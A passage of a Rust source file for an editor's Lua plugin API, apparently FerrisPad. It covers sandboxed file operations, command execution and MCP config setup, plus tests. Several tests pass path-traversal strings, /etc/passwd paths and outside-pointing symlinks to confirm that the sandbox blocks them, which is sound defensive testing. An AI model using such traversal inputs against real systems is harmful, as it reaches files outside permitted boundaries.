//! Editor API exposed to Lua plugins.
//!
//! This module provides a read-only API for plugins to access
//! document information and perform logging.
//!
//! Also provides controlled access to external commands for linting.
//!
//! ## Security
//!
//! All file system operations are sandboxed to the project root directory.
//! Path traversal attacks (e.g., `../../etc/passwd`) are blocked.

mod commands;
mod editor;
mod filesystem;
mod sandbox;

use mlua::{UserData, UserDataMethods};
use std::collections::HashMap;
use std::path::PathBuf;

use super::security::find_project_root;
use crate::app::domain::document::OpenText;
use crate::app::services::disk_state::DiskState;
use crate::app::services::file_moves::FileMove;

/// Editor state passed to plugin hooks.
/// This is a snapshot of the current document state.
#[derive(Debug, Clone, Default)]
pub struct EditorApi {
    /// Current document content (for hooks that need it)
    pub text: Option<String>,

    /// What the tab holds of its file (menu actions only), for `part_of`
    pub open: Option<OpenText>,

    /// Current file path (None for untitled documents)
    pub file_path: Option<String>,

    /// Detected language/syntax name
    pub language: Option<String>,

    /// Whether the document has unsaved changes
    pub is_dirty: bool,

    /// Cursor position in the buffer
    pub cursor_position: i32,

    /// Selected text (if any)
    pub selection: Option<String>,

    /// Project root directory for sandbox validation.
    /// File system operations are restricted to this directory.
    pub project_root: Option<PathBuf>,

    /// Plugin name (for permission checking and logging)
    pub plugin_name: Option<String>,

    /// Commands this plugin is allowed to execute.
    /// Empty means no commands are allowed (strict mode).
    pub allowed_commands: Vec<String>,

    /// Plugin-specific configuration from user settings.
    /// Key-value pairs configured via Plugins > {Plugin} > Settings.
    pub config: HashMap<String, String>,

    /// Where writes are refused (T0168). `None` uses this user's policy
    /// ([`HomeWritePolicy::from_env`]); tests set a fake home.
    pub write_policy: Option<super::security::HomeWritePolicy>,

    /// This user's policy, built on the first write of this API (one hook
    /// call), not on every write.
    policy_cache: std::cell::OnceCell<super::security::HomeWritePolicy>,

    /// The files this hook call has read, written, created, moved or
    /// removed, as it left them: `write_file` refuses to replace one that
    /// changed since (T0236).
    seen: std::cell::RefCell<HashMap<PathBuf, DiskState>>,

    /// Where `rename` tells what it moved: the runtime's list (T0258).
    pub(super) moves: std::rc::Rc<std::cell::RefCell<Vec<FileMove>>>,
}

impl EditorApi {
    /// The write policy in force for this API's file operations.
    pub(crate) fn home_write_policy(&self) -> &super::security::HomeWritePolicy {
        match &self.write_policy {
            Some(policy) => policy,
            None => self
                .policy_cache
                .get_or_init(super::security::HomeWritePolicy::from_env),
        }
    }
}

impl EditorApi {
    /// Compute project root from a file path
    fn compute_project_root(path: Option<&str>) -> Option<PathBuf> {
        path.and_then(|p| find_project_root(std::path::Path::new(p)))
    }

    /// Create an EditorApi with a known project root directory (for init/shutdown hooks)
    pub fn with_project_root(root: Option<String>) -> Self {
        Self {
            project_root: root.map(PathBuf::from),
            ..Default::default()
        }
    }

    /// Create an EditorApi with just a file path (for open/close hooks)
    pub fn with_path(path: Option<String>) -> Self {
        let project_root = Self::compute_project_root(path.as_deref());
        Self {
            file_path: path,
            project_root,
            ..Default::default()
        }
    }

    /// Create an EditorApi with content for save hooks
    pub fn with_content(path: String, content: String) -> Self {
        let project_root = Self::compute_project_root(Some(&path));
        Self {
            text: Some(content),
            file_path: Some(path),
            project_root,
            ..Default::default()
        }
    }

    /// Create an EditorApi with optional path and content for highlight request hooks
    pub fn with_path_and_content(path: Option<String>, content: String) -> Self {
        let project_root = Self::compute_project_root(path.as_deref());
        Self {
            text: Some(content),
            file_path: path,
            project_root,
            ..Default::default()
        }
    }

    /// Create an EditorApi for text change hooks
    pub fn for_text_change(
        position: i32,
        _inserted_len: i32,
        _deleted_len: i32,
        path: Option<String>,
    ) -> Self {
        let project_root = Self::compute_project_root(path.as_deref());
        Self {
            file_path: path,
            cursor_position: position,
            project_root,
            ..Default::default()
        }
    }
}

impl UserData for EditorApi {
    fn add_methods<M: UserDataMethods<Self>>(methods: &mut M) {
        // ── Editor query methods ─────────────────────────────────────
        methods.add_method("get_text", editor::get_text);
        methods.add_method("part_of", editor::part_of);
        methods.add_method("get_file_path", editor::get_file_path);
        methods.add_method("get_language", editor::get_language);
        methods.add_method("is_dirty", editor::is_dirty);
        methods.add_method("get_cursor_position", editor::get_cursor_position);
        methods.add_method("get_selection", editor::get_selection);
        methods.add_method("get_line", editor::get_line);
        methods.add_method("get_file_extension", editor::get_file_extension);
        methods.add_method("log", editor::log);
        methods.add_method("get_file_dir", editor::get_file_dir);
        methods.add_method("get_project_root", editor::get_project_root);
        methods.add_method("get_config", editor::get_config);
        methods.add_method("get_config_number", editor::get_config_number);
        methods.add_method("get_config_bool", editor::get_config_bool);
        methods.add_method("get_mcp_port", editor::get_mcp_port);
        methods.add_method("setup_mcp_config", editor::setup_mcp_config);
        methods.add_method("remove_mcp_config", editor::remove_mcp_config);

        // ── Command execution ────────────────────────────────────────
        methods.add_method("run_command", commands::run_command);
        methods.add_method("command_exists", commands::command_exists);

        // ── Filesystem operations ────────────────────────────────────
        methods.add_method("file_exists", filesystem::file_exists);
        methods.add_method("read_file", filesystem::read_file);
        methods.add_method("is_file", filesystem::is_file);
        methods.add_method("list_dir", filesystem::list_dir);
        methods.add_method("scan_dir", filesystem::scan_dir);
        methods.add_method("create_file", filesystem::create_file);
        methods.add_method("write_file", filesystem::write_file);
        methods.add_method("create_dir", filesystem::create_dir);
        methods.add_method("rename", filesystem::rename);
        methods.add_method("remove", filesystem::remove);

        // ── Git & diff ───────────────────────────────────────────────
        methods.add_method("git_status", filesystem::git_status);
        methods.add_method("diff_text", filesystem::diff_text);
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use std::path::Path;

    #[test]
    fn test_editor_api_default() {
        let api = EditorApi::default();
        assert!(api.text.is_none());
        assert!(api.file_path.is_none());
        assert!(!api.is_dirty);
        assert_eq!(api.cursor_position, 0);
    }

    #[test]
    fn test_editor_api_with_path() {
        let api = EditorApi::with_path(Some("/test/file.txt".to_string()));
        assert_eq!(api.file_path, Some("/test/file.txt".to_string()));
    }

    #[test]
    fn test_editor_api_with_content() {
        let api = EditorApi::with_content("/test/file.txt".to_string(), "hello world".to_string());
        assert_eq!(api.file_path, Some("/test/file.txt".to_string()));
        assert_eq!(api.text, Some("hello world".to_string()));
    }

    // ── Filesystem API tests ────────────────────────────────────────

    use crate::app::plugins::security::HomeWritePolicy;
    use mlua::ObjectLike;
    use tempfile::tempdir;

    /// Helper: create an EditorApi with a temp dir as project root
    fn api_with_root(root: &Path) -> EditorApi {
        EditorApi {
            project_root: Some(root.to_path_buf()),
            ..Default::default()
        }
    }

    #[test]
    fn test_resolve_and_validate_inside() {
        let dir = tempdir().unwrap();
        let root = dir.path();
        std::fs::write(root.join("file.txt"), "hi").unwrap();

        let result = sandbox::resolve_and_validate("file.txt", root).unwrap();
        assert!(result.is_some());
    }

    #[test]
    fn test_resolve_and_validate_outside_blocked() {
        let dir = tempdir().unwrap();
        let root = dir.path();

        let result = sandbox::resolve_and_validate("/etc/passwd", root).unwrap();
        assert!(result.is_none(), "Path outside project root should be None");
    }

    #[test]
    fn test_scan_dir_recursive_depth() {
        let dir = tempdir().unwrap();
        let root = dir.path();
        // Create: root/a/b/c/d.txt (depth 3 dirs + 1 file)
        let deep = root.join("a").join("b").join("c");
        std::fs::create_dir_all(&deep).unwrap();
        std::fs::write(deep.join("d.txt"), "deep").unwrap();

        // max_depth=2 should NOT reach c/ or d.txt
        let mut results = Vec::new();
        sandbox::scan_dir_recursive(
            root,
            root,
            2,
            1,
            &mut results,
            &std::collections::HashSet::new(),
        );
        let paths: Vec<&str> = results.iter().map(|e| e.rel_path.as_str()).collect();
        assert!(paths.contains(&"a"), "Should find a/");
        assert!(paths.contains(&"a/b"), "Should find a/b/");
        assert!(!paths.contains(&"a/b/c"), "Depth 2 should not reach a/b/c/");
        assert!(
            !paths.contains(&"a/b/c/d.txt"),
            "Depth 2 should not reach a/b/c/d.txt"
        );
    }

    #[test]
    fn test_scan_dir_recursive_full() {
        let dir = tempdir().unwrap();
        let root = dir.path();
        std::fs::create_dir(root.join("sub")).unwrap();
        std::fs::write(root.join("sub").join("hello.txt"), "hi").unwrap();
        std::fs::write(root.join("top.txt"), "top").unwrap();

        let mut results = Vec::new();
        sandbox::scan_dir_recursive(
            root,
            root,
            5,
            1,
            &mut results,
            &std::collections::HashSet::new(),
        );

        let names: Vec<&str> = results.iter().map(|e| e.name.as_str()).collect();
        assert!(names.contains(&"sub"));
        assert!(names.contains(&"hello.txt"));
        assert!(names.contains(&"top.txt"));

        // Check is_dir flag
        let sub_entry = results.iter().find(|e| e.name == "sub").unwrap();
        assert!(sub_entry.is_dir, "sub should be a directory");
        let file_entry = results.iter().find(|e| e.name == "top.txt").unwrap();
        assert!(!file_entry.is_dir, "top.txt should not be a directory");
    }

    // The following tests exercise the methods via mlua to confirm they work end-to-end.

    #[test]
    fn test_lua_is_file() {
        let dir = tempdir().unwrap();
        let root = dir.path();
        std::fs::write(root.join("exists.txt"), "data").unwrap();
        std::fs::create_dir(root.join("adir")).unwrap();

        let lua = mlua::Lua::new();
        let api = api_with_root(root);
        lua.scope(|scope| {
            let ud = scope.create_userdata(api).unwrap();
            let is_file: mlua::Function = ud.get("is_file").unwrap();

            let yes: bool = is_file
                .call((&ud, root.join("exists.txt").to_str().unwrap().to_string()))
                .unwrap();
            assert!(yes, "exists.txt should be a file");

            let no: bool = is_file
                .call((&ud, root.join("adir").to_str().unwrap().to_string()))
                .unwrap();
            assert!(!no, "adir is a directory, not a file");

            let no2: bool = is_file
                .call((&ud, root.join("nope.txt").to_str().unwrap().to_string()))
                .unwrap();
            assert!(!no2, "nope.txt does not exist");
            Ok(())
        })
        .unwrap();
    }

    #[test]
    fn test_lua_list_dir() {
        let dir = tempdir().unwrap();
        let root = dir.path();
        std::fs::write(root.join("a.txt"), "").unwrap();
        std::fs::create_dir(root.join("sub")).unwrap();

        let lua = mlua::Lua::new();
        let api = api_with_root(root);
        lua.scope(|scope| {
            let ud = scope.create_userdata(api).unwrap();
            let list_dir: mlua::Function = ud.get("list_dir").unwrap();

            let tbl: mlua::Table = list_dir
                .call((&ud, root.to_str().unwrap().to_string()))
                .unwrap();
            let len = tbl.len().unwrap();
            assert!(len >= 2, "Should have at least 2 entries, got {}", len);
            Ok(())
        })
        .unwrap();
    }

    #[test]
    fn test_lua_create_file_and_remove() {
        let dir = tempdir().unwrap();
        let root = dir.path();

        let lua = mlua::Lua::new();
        let api = api_with_root(root);
        let file_path = root.join("new.txt");
        let file_str = file_path.to_str().unwrap().to_string();

        lua.scope(|scope| {
            let ud = scope.create_userdata(api).unwrap();

            // create_file
            let create: mlua::Function = ud.get("create_file").unwrap();
            let (ok, err): (bool, String) = create.call((&ud, file_str.clone())).unwrap();
            assert!(ok, "create_file should succeed: {}", err);
            assert!(file_path.exists());

            // create_file again should fail (create_new)
            let (ok2, _): (bool, String) = create.call((&ud, file_str.clone())).unwrap();
            assert!(!ok2, "create_file on existing file should fail");

            // remove
            let remove: mlua::Function = ud.get("remove").unwrap();
            let (ok3, err3): (bool, String) = remove.call((&ud, file_str.clone())).unwrap();
            assert!(ok3, "remove should succeed: {}", err3);
            assert!(!file_path.exists());
            Ok(())
        })
        .unwrap();
    }

    #[test]
    fn test_lua_create_dir_and_rename() {
        let dir = tempdir().unwrap();
        let root = dir.path();

        let lua = mlua::Lua::new();
        let api = api_with_root(root);
        let dir_path = root.join("nested").join("deep");
        let dir_str = dir_path.to_str().unwrap().to_string();
        let renamed = root.join("nested").join("renamed");
        let renamed_str = renamed.to_str().unwrap().to_string();

        lua.scope(|scope| {
            let ud = scope.create_userdata(api).unwrap();

            // create_dir (nested)
            let mkdir: mlua::Function = ud.get("create_dir").unwrap();
            let (ok, err): (bool, String) = mkdir.call((&ud, dir_str.clone())).unwrap();
            assert!(ok, "create_dir should succeed: {}", err);
            assert!(dir_path.is_dir());

            // rename
            let rename_fn: mlua::Function = ud.get("rename").unwrap();
            let (ok2, err2): (bool, String) = rename_fn.call((&ud, dir_str, renamed_str)).unwrap();
            assert!(ok2, "rename should succeed: {}", err2);
            assert!(renamed.is_dir());
            assert!(!dir_path.exists());
            Ok(())
        })
        .unwrap();
    }

    #[test]
    fn test_lua_remove_dir_recursive() {
        let dir = tempdir().unwrap();
        let root = dir.path();
        let sub = root.join("to_delete");
        std::fs::create_dir(&sub).unwrap();
        std::fs::write(sub.join("child.txt"), "data").unwrap();

        let lua = mlua::Lua::new();
        let api = api_with_root(root);

        lua.scope(|scope| {
            let ud = scope.create_userdata(api).unwrap();
            let remove: mlua::Function = ud.get("remove").unwrap();
            let (ok, err): (bool, String) = remove
                .call((&ud, sub.to_str().unwrap().to_string()))
                .unwrap();
            assert!(ok, "remove dir should succeed: {}", err);
            assert!(!sub.exists());
            Ok(())
        })
        .unwrap();
    }

    #[test]
    fn test_lua_scan_dir() {
        let dir = tempdir().unwrap();
        let root = dir.path();
        std::fs::create_dir(root.join("src")).unwrap();
        std::fs::write(root.join("src").join("main.rs"), "fn main(){}").unwrap();
        std::fs::write(root.join("README.md"), "# Hi").unwrap();

        let lua = mlua::Lua::new();
        let api = api_with_root(root);

        lua.scope(|scope| {
            let ud = scope.create_userdata(api).unwrap();
            let scan: mlua::Function = ud.get("scan_dir").unwrap();
            let tbl: mlua::Table = scan
                .call((&ud, root.to_str().unwrap().to_string()))
                .unwrap();

            let len = tbl.len().unwrap();
            assert!(
                len >= 3,
                "Should have src/, src/main.rs, README.md; got {}",
                len
            );
            Ok(())
        })
        .unwrap();
    }

    /// T0218: `scan_dir(root, 2.5)` scans to depth 2, as with mlua 0.10,
    /// instead of an error from mlua 0.12.2's stricter conversion.
    #[test]
    fn scan_dir_truncates_a_max_depth_with_a_fraction() {
        let dir = tempdir().unwrap();
        let root = dir.path();
        std::fs::create_dir_all(root.join("a").join("b").join("c")).unwrap();

        let lua = mlua::Lua::new();
        let api = api_with_root(root);

        lua.scope(|scope| {
            let ud = scope.create_userdata(api).unwrap();
            lua.globals().set("api", &ud).unwrap();
            lua.globals().set("root", root.to_str().unwrap()).unwrap();
            let paths = |depth: &str| -> Vec<String> {
                let tbl: mlua::Table = lua
                    .load(format!("return api:scan_dir(root, {depth})"))
                    .eval()
                    .unwrap();
                tbl.sequence_values::<mlua::Table>()
                    .map(|entry| entry.unwrap().get::<String>("rel_path").unwrap())
                    .collect()
            };
            let at_2_5 = paths("2.5");
            assert_eq!(at_2_5, paths("2"));
            assert_ne!(at_2_5, paths("3"));
            Ok(())
        })
        .unwrap();
    }

    #[test]
    fn test_lua_blocked_outside_root() {
        let dir = tempdir().unwrap();
        let root = dir.path();

        let lua = mlua::Lua::new();
        let api = api_with_root(root);

        lua.scope(|scope| {
            let ud = scope.create_userdata(api).unwrap();

            // create_file outside root
            let create: mlua::Function = ud.get("create_file").unwrap();
            let (ok, _): (bool, String) = create
                .call((&ud, "/tmp/should_not_exist_ferrispad_test.txt".to_string()))
                .unwrap();
            assert!(!ok, "create_file outside root should fail");

            // remove outside root
            let remove: mlua::Function = ud.get("remove").unwrap();
            let (ok2, _): (bool, String) = remove.call((&ud, "/etc/passwd".to_string())).unwrap();
            assert!(!ok2, "remove outside root should fail");
            Ok(())
        })
        .unwrap();
    }

    // ── S1: resolve_and_validate NotFound bypass tests ────────────────

    #[test]
    fn test_resolve_and_validate_notfound_absolute_outside_blocked() {
        let dir = tempdir().unwrap();
        let root = dir.path();

        // Absolute path where parent doesn't exist — should be blocked, not bypassed
        let result = sandbox::resolve_and_validate("/nonexistent_dir_xyz/evil.txt", root).unwrap();
        assert!(
            result.is_none(),
            "Absolute path with nonexistent parent outside root should be None"
        );
    }

    #[test]
    fn test_resolve_and_validate_traversal_nonexistent_parent_blocked() {
        let dir = tempdir().unwrap();
        let root = dir.path();

        // Traversal where intermediate dir doesn't exist
        let result = sandbox::resolve_and_validate("../../nonexistent/file.txt", root).unwrap();
        assert!(
            result.is_none(),
            "Traversal through nonexistent parent should be blocked"
        );
    }

    #[test]
    fn test_resolve_and_validate_notfound_inside_allowed() {
        let dir = tempdir().unwrap();
        let root = dir.path();
        // Create a subdir so the parent exists inside the root
        std::fs::create_dir(root.join("subdir")).unwrap();

        // New file in existing subdir inside root — should be allowed
        let result = sandbox::resolve_and_validate("subdir/new_file.txt", root).unwrap();
        assert!(
            result.is_some(),
            "New file in existing subdir inside root should be allowed"
        );
    }

    // Regression (T0002, audit S2): traversal hidden BEHIND a missing directory.
    // Because `missing/` doesn't exist, `canonicalize` fails on every ancestor
    // that contains it, so the old ancestor-walk popped straight up to `root`
    // (which is in-root) and returned the raw joined path with `..` intact.
    // `create_dir_all`/`fs::write` then resolve the `..` against the kernel and
    // materialise a target OUTSIDE the sandbox.
    #[test]
    fn test_resolve_and_validate_traversal_behind_missing_dir_blocked() {
        let dir = tempdir().unwrap();
        let root = dir.path();

        let result = sandbox::resolve_and_validate("missing/../../escaped", root).unwrap();
        assert!(
            result.is_none(),
            "traversal hidden behind a missing dir must be blocked, got {:?}",
            result
        );
    }

    // Positive counterpart: deep not-yet-existing dirs that stay inside the root
    // (the create_dir_all use case) must still be allowed and returned in-root.
    #[test]
    fn test_resolve_and_validate_deep_new_dirs_inside_allowed() {
        let dir = tempdir().unwrap();
        let root = dir.path();

        let result = sandbox::resolve_and_validate("a/b/c.txt", root).unwrap();
        let resolved = result.expect("deep new dirs inside root should be allowed");
        let canonical_root = std::fs::canonicalize(root).unwrap();
        assert!(
            resolved.starts_with(&canonical_root),
            "returned path must stay inside root: {:?}",
            resolved
        );
    }

    // ── T0090: one physical path rule (in-root symlinks) ──────────────

    /// `root/` (the project) and `outside/` (must stay untouched), side by side.
    #[cfg(unix)]
    fn root_and_outside() -> (tempfile::TempDir, std::path::PathBuf, std::path::PathBuf) {
        let dir = tempdir().unwrap();
        let root = dir.path().join("root");
        let outside = dir.path().join("outside");
        std::fs::create_dir(&root).unwrap();
        std::fs::create_dir(&outside).unwrap();
        (dir, root, outside)
    }

    fn call2(api: EditorApi, method: &str, a: &str, b: &str) -> (bool, String) {
        let lua = mlua::Lua::new();
        lua.scope(|scope| {
            let ud = scope.create_userdata(api).unwrap();
            let f: mlua::Function = ud.get(method).unwrap();
            Ok(
                f.call::<(bool, String)>((&ud, a.to_string(), b.to_string()))
                    .unwrap(),
            )
        })
        .unwrap()
    }

    #[cfg(unix)]
    fn call1(api: EditorApi, method: &str, a: &str) -> (bool, String) {
        let lua = mlua::Lua::new();
        lua.scope(|scope| {
            let ud = scope.create_userdata(api).unwrap();
            let f: mlua::Function = ud.get(method).unwrap();
            Ok(f.call::<(bool, String)>((&ud, a.to_string())).unwrap())
        })
        .unwrap()
    }

    #[cfg(unix)]
    #[test]
    fn plugin_path_write_file_through_in_root_symlink_is_rejected() {
        let (_d, root, outside) = root_and_outside();
        std::os::unix::fs::symlink(&outside, root.join("link")).unwrap();
        let (ok, _) = call2(
            api_with_root(&root),
            "write_file",
            "link/newdir/pwned.txt",
            "x",
        );
        assert!(
            !outside.join("newdir").exists(),
            "write_file escaped through root/link"
        );
        assert!(!ok, "write_file through an in-root symlink must fail");
    }

    #[cfg(unix)]
    #[test]
    fn plugin_path_create_dir_through_in_root_symlink_is_rejected() {
        let (_d, root, outside) = root_and_outside();
        std::os::unix::fs::symlink(&outside, root.join("link")).unwrap();
        let (ok, _) = call1(api_with_root(&root), "create_dir", "link/a/b");
        assert!(
            !outside.join("a").exists(),
            "create_dir escaped through root/link"
        );
        assert!(!ok, "create_dir through an in-root symlink must fail");
    }

    #[cfg(unix)]
    #[test]
    fn plugin_path_dangling_symlink_is_not_written_through() {
        let (_d, root, outside) = root_and_outside();
        let target = outside.join("new.txt");
        std::os::unix::fs::symlink(&target, root.join("dangle")).unwrap();
        let (ok_write, _) = call2(api_with_root(&root), "write_file", "dangle", "x");
        assert!(
            !target.exists(),
            "write_file followed a dangling in-root symlink"
        );
        assert!(!ok_write);
        let (ok_create, _) = call1(api_with_root(&root), "create_file", "dangle");
        assert!(
            !target.exists(),
            "create_file followed a dangling in-root symlink"
        );
        assert!(!ok_create);
    }

    /// The port file holds `<port>\n<token>\n`: editor:get_mcp_port()
    /// reads the port from it, and only the port.
    #[test]
    fn plugin_mcp_port_reads_the_two_line_port_file() {
        let dir = tempdir().unwrap();
        let file = dir.path().join("mcp-port");
        std::fs::write(&file, format!("4242\n{}\n", "ab".repeat(32))).unwrap();
        assert_eq!(editor::mcp_port_from(Some(file)), Some(4242));
        assert_eq!(editor::mcp_port_from(Some(dir.path().join("none"))), None);
        assert_eq!(editor::mcp_port_from(None), None);
    }

    /// editor:setup_mcp_config() finds the port in the two-line port file,
    /// and the token never reaches the files it writes.
    #[cfg(unix)]
    #[test]
    fn plugin_mcp_setup_config_reads_the_two_line_port_file() {
        let (_d, root, outside) = root_and_outside();
        let token = "cd".repeat(32);
        let port_file = outside.join("mcp-port");
        std::fs::write(&port_file, format!("4242\n{token}\n")).unwrap();
        let api = api_with_root(&root);
        let (ok, err, program) = editor::setup_mcp_config_with(
            &api,
            root.to_string_lossy().into_owned(),
            Some(port_file),
        )
        .unwrap();
        assert!(ok, "setup_mcp_config failed: {err}");
        let written = std::fs::read_to_string(root.join(".mcp.json")).unwrap();
        assert!(!written.contains(&token), "the token reached .mcp.json");
        let own = std::env::current_exe().unwrap();
        assert_eq!(program.as_deref(), own.to_str());
    }

    /// T0263: the path a plugin gets is this program's, whatever the
    /// project's `.mcp.json` says, and only FerrisPad's own file is replaced
    /// or removed.
    #[cfg(unix)]
    #[test]
    fn plugin_mcp_config_of_the_user_stays() {
        let (_d, root, outside) = root_and_outside();
        let port_file = outside.join("mcp-port");
        std::fs::write(&port_file, "4242\nabcd\n").unwrap();
        let file = root.join(".mcp.json");
        let own = std::env::current_exe().unwrap();
        let own = own.to_str().unwrap();
        let name = own.rsplit('/').next().unwrap();
        let ours = editor::mcp_config_text(own);
        let setup = || {
            let dir = root.to_string_lossy().into_owned();
            let api = api_with_root(&root);
            let answer = editor::setup_mcp_config_with(&api, dir, Some(port_file.clone()));
            assert_eq!(answer.unwrap(), (true, String::new(), Some(own.into())));
            std::fs::read_to_string(&file).unwrap()
        };
        let remove = || {
            call1(
                api_with_root(&root),
                "remove_mcp_config",
                root.to_str().unwrap(),
            )
            .0
        };

        assert_eq!(setup(), ours);
        assert!(remove());
        assert!(!file.exists());

        // Left by this program at another path.
        let old = editor::mcp_config_text(&format!("/old \"place\"/{name}"));
        std::fs::write(&file, &old).unwrap();
        assert!(!remove());
        assert_eq!(setup(), ours);

        for users in [
            editor::mcp_config_text("/usr/bin/env"),
            editor::mcp_config_text(name),
            old.replace("--mcp-server", "--other"),
            old.clone() + "\n",
            ours.replace("  ", " "),
            r#"{"mcpServers": {"other": {"command": "x"}}}"#.to_string(),
            "not json".to_string(),
        ] {
            std::fs::write(&file, &users).unwrap();
            assert_eq!(setup(), users);
            assert!(!remove());
            assert_eq!(std::fs::read_to_string(&file).unwrap(), users);
        }
    }

    /// T0263: git ignores the plugin's files, each named once, also next to
    /// an `.mcp.json` of the user, which the user may keep in git.
    #[cfg(unix)]
    #[test]
    fn plugin_mcp_setup_keeps_its_files_out_of_git() {
        let settings = ".claude/settings.local.json";
        let both = format!(".mcp.json\n{settings}\n");
        for (users_mcp, before, after) in [
            (false, None, both.clone()),
            (false, Some("target"), format!("target\n{both}")),
            (false, Some(both.as_str()), both.clone()),
            (
                false,
                Some("/.mcp.json\r\n.claude/\r\n"),
                "/.mcp.json\r\n.claude/\r\n".into(),
            ),
            (
                false,
                Some(".*\n!.claude/\n"),
                format!(".*\n!.claude/\n{both}"),
            ),
            (
                false,
                Some("# not .mcp.json\n!.claude/settings.local.json\n"),
                "# not .mcp.json\n!.claude/settings.local.json\n.mcp.json\n".into(),
            ),
            (true, Some("target\n"), format!("target\n{settings}\n")),
        ] {
            let (_d, root, _outside) = root_and_outside();
            let file = root.join(".gitignore");
            if users_mcp {
                std::fs::write(root.join(".mcp.json"), "{}").unwrap();
            }
            if let Some(text) = before {
                std::fs::write(&file, text).unwrap();
            }
            for _ in 0..2 {
                let canonical = std::fs::canonicalize(&root).unwrap();
                let policy = HomeWritePolicy::from_env();
                editor::write_mcp_files(&canonical, &root, "/bin/ferrispad", &policy).unwrap();
                assert_eq!(std::fs::read_to_string(&file).unwrap(), after, "{before:?}");
            }
        }
    }

    /// T0263: without FerrisPad's server there is no `.mcp.json` to write, but
    /// the plugin gets the path and writes its settings: git ignores them.
    #[cfg(unix)]
    #[test]
    fn plugin_mcp_setup_without_a_server_still_ignores_the_settings() {
        let (_d, root, outside) = root_and_outside();
        let own = std::env::current_exe().unwrap();
        for port_file in [None, Some(outside.join("mcp-port"))] {
            let dir = root.to_string_lossy().into_owned();
            let api = api_with_root(&root);
            let (ok, why, program) = editor::setup_mcp_config_with(&api, dir, port_file).unwrap();
            assert_eq!((ok, why.as_str()), (false, "MCP port not available"));
            assert_eq!(program.as_deref(), own.to_str());
            assert!(!root.join(".mcp.json").exists());
            assert_eq!(
                std::fs::read_to_string(root.join(".gitignore")).unwrap_or_default(),
                ".claude/settings.local.json\n"
            );
        }
    }

    /// T0263: a `.gitignore` that is not UTF-8 stays byte for byte, and one
    /// that cannot be read or written costs the plugin nothing but the lines:
    /// it still gets FerrisPad's path, with the reason for the log.
    #[cfg(unix)]
    #[test]
    fn plugin_mcp_setup_leaves_a_gitignore_it_cannot_read() {
        let (_d, root, outside) = root_and_outside();
        let port_file = outside.join("mcp-port");
        std::fs::write(&port_file, "4242\nabcd\n").unwrap();
        let file = root.join(".gitignore");
        let latin1: &[u8] = b"target\ncaff\xe8/\n";
        let own = std::env::current_exe().unwrap();
        let setup = || {
            let dir = root.to_string_lossy().into_owned();
            let api = api_with_root(&root);
            let (ok, why, program) =
                editor::setup_mcp_config_with(&api, dir, Some(port_file.clone())).unwrap();
            assert!(!ok && why.contains(".gitignore"), "{ok} {why}");
            assert_eq!(program.as_deref(), own.to_str());
            assert!(root.join(".mcp.json").exists());
        };

        std::fs::write(&file, latin1).unwrap();
        let canonical = std::fs::canonicalize(&root).unwrap();
        let policy = HomeWritePolicy::from_env();
        let _ = editor::write_mcp_files(&canonical, &root, "/bin/ferrispad", &policy);
        assert_eq!(std::fs::read(&file).unwrap(), latin1);
        setup();
        assert_eq!(std::fs::read(&file).unwrap(), latin1);

        std::fs::remove_file(&file).unwrap();
        std::fs::create_dir(&file).unwrap();
        setup();
    }

    /// T0263: at exit the plugin has one project root, or none, and removes
    /// FerrisPad's own file from every project set up in this run.
    #[cfg(unix)]
    #[test]
    fn plugin_mcp_config_is_removed_from_every_project_set_up() {
        let (_d, root, outside) = root_and_outside();
        let port_file = outside.join("mcp-port");
        std::fs::write(&port_file, "4242\nabcd\n").unwrap();
        let (_d2, other, _) = root_and_outside();
        let (_d3, never, _) = root_and_outside();
        let own = std::env::current_exe().unwrap();
        std::fs::write(
            never.join(".mcp.json"),
            editor::mcp_config_text(own.to_str().unwrap()),
        )
        .unwrap();
        for dir in [&root, &other] {
            let name = dir.to_string_lossy().into_owned();
            let api = api_with_root(dir);
            editor::setup_mcp_config_with(&api, name, Some(port_file.clone())).unwrap();
            assert!(dir.join(".mcp.json").exists());
        }
        let remove = |api, dir: &std::path::Path| {
            let gone = call1(api, "remove_mcp_config", dir.to_str().unwrap()).0;
            assert_eq!(gone, !dir.join(".mcp.json").exists());
            gone
        };
        assert!(remove(api_with_root(&root), &other));
        assert!(remove(EditorApi::default(), &root));
        assert!(!remove(api_with_root(&root), &never));
    }

    #[cfg(unix)]
    #[test]
    fn plugin_path_mcp_config_does_not_follow_symlinks() {
        // A dangling .mcp.json link pointing outside.
        let (_d, root, outside) = root_and_outside();
        let target = outside.join("mcp.json");
        std::os::unix::fs::symlink(&target, root.join(".mcp.json")).unwrap();
        let canonical_root = std::fs::canonicalize(&root).unwrap();
        let res = editor::write_mcp_files(
            &canonical_root,
            &root,
            "/bin/ferrispad",
            &HomeWritePolicy::from_env(),
        );
        assert!(!target.exists(), ".mcp.json written through a symlink");
        assert!(res.is_err());

        // A .gitignore link to an outside file.
        let (_d2, root2, outside2) = root_and_outside();
        let victim = outside2.join("victim");
        std::fs::write(&victim, "keep\n").unwrap();
        std::os::unix::fs::symlink(&victim, root2.join(".gitignore")).unwrap();
        let canonical_root2 = std::fs::canonicalize(&root2).unwrap();
        let res2 = editor::write_mcp_files(
            &canonical_root2,
            &root2,
            "/bin/ferrispad",
            &HomeWritePolicy::from_env(),
        );
        assert_eq!(
            std::fs::read_to_string(&victim).unwrap(),
            "keep\n",
            ".gitignore written through a symlink"
        );
        assert!(res2.is_err());
    }

    /// The macOS `/var` → `/private/var` case: the root is given through an
    /// alias symlink and the plugin passes absolute paths under that alias.
    #[cfg(unix)]
    #[test]
    fn plugin_path_absolute_path_under_root_alias_is_accepted() {
        let (d, real_root, _outside) = root_and_outside();
        let alias = d.path().join("alias");
        std::os::unix::fs::symlink(&real_root, &alias).unwrap();
        let deep = alias.join("nested").join("deep");
        let (ok, err) = call1(api_with_root(&alias), "create_dir", deep.to_str().unwrap());
        assert!(ok, "create_dir under the root alias must succeed: {err}");
        assert!(real_root.join("nested/deep").is_dir());
        let renamed = alias.join("nested").join("renamed");
        let (ok2, err2) = call2(
            api_with_root(&alias),
            "rename",
            deep.to_str().unwrap(),
            renamed.to_str().unwrap(),
        );
        assert!(ok2, "rename under the root alias must succeed: {err2}");
        assert!(real_root.join("nested/renamed").is_dir());
    }

    // ── T0252: rename never replaces what has the new name ────────────

    /// The names in `dir`, sorted, as the file system stores them.
    fn names_in(dir: &Path) -> Vec<String> {
        let mut names: Vec<String> = std::fs::read_dir(dir)
            .unwrap()
            .map(|e| e.unwrap().file_name().to_string_lossy().into_owned())
            .collect();
        names.sort();
        names
    }

    /// The Lua `rename`, for a user whose home and settings are not here: on
